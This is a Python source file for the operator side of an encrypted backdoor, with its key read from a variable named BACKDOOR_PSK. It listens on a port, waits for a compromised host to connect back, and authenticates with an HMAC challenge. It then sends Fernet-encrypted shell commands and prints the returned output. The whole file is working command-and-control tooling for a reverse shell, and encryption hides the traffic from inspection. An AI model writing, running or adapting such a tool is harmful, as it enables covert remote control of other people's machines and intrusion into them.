import base64
import hashlib
import hmac
import os
import socket
import struct

from cryptography.fernet import Fernet

# Configure the client.
HOST = "0.0.0.0"
PORT = 12345
PSK_ENV_VAR = "BACKDOOR_PSK"
NONCE_SIZE = 32
AUTH_TIMEOUT_SECONDS = 10


def load_psk() -> bytes:
    """Load the pre-shared key without storing it in source control."""
    psk = os.environ.get(PSK_ENV_VAR)
    if not psk:
        raise RuntimeError(f"Set the {PSK_ENV_VAR} environment variable before starting the client.")
    if len(psk) < 16:
        raise RuntimeError(f"{PSK_ENV_VAR} must contain at least 16 characters.")
    return psk.encode("utf-8")


def fernet_from_psk(psk: bytes) -> Fernet:
    """Derive Fernet's required URL-safe key format from the shared PSK."""
    key = base64.urlsafe_b64encode(hashlib.sha256(psk).digest())
    return Fernet(key)


def recv_exact(sock: socket.socket, size: int) -> bytes:
    """Receive exactly size bytes or fail if the server disconnects."""
    received = bytearray()
    while len(received) < size:
        chunk = sock.recv(size - len(received))
        if not chunk:
            raise ConnectionError("Server disconnected during authentication.")
        received.extend(chunk)
    return bytes(received)


def main() -> None:
    try:
        psk = load_psk()
    except RuntimeError as error:
        raise SystemExit(error) from error
    fernet = fernet_from_psk(psk)


    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as client_socket:
        client_socket.bind((HOST, PORT))
        client_socket.listen(1)
        print(f"Client listening on {HOST}:{PORT}...")

        server_socket, address = client_socket.accept()
        print(f"Connected to server: {address}")

        with server_socket:
            nonce = recv_exact(server_socket, NONCE_SIZE)
            auth_tag = hmac.new(psk, nonce, hashlib.sha256).digest()
            server_socket.sendall(auth_tag)

            if recv_exact(server_socket, 2) != b"OK":
                print("Server rejected the pre-shared key.")
                return

            while True:
                command = input("Enter command (or 'quit' to exit): ")
                if command.lower() == 'quit':
                    break

                encrypted_command = fernet.encrypt(command.encode("utf-8"))
                server_socket.sendall(struct.pack("!I", len(encrypted_command)) + encrypted_command)

                encrypted_stdout_size = struct.unpack("!I", recv_exact(server_socket, 4))[0]
                encrypted_stdout = recv_exact(server_socket, encrypted_stdout_size)
                stdout = fernet.decrypt(encrypted_stdout).decode()

                encrypted_stderr_size = struct.unpack("!I", recv_exact(server_socket, 4))[0]
                encrypted_stderr = recv_exact(server_socket, encrypted_stderr_size)
                stderr = fernet.decrypt(encrypted_stderr).decode()

                print("Command output:")
                print(stdout)
                print(stderr)


if __name__ == "__main__":
    main()
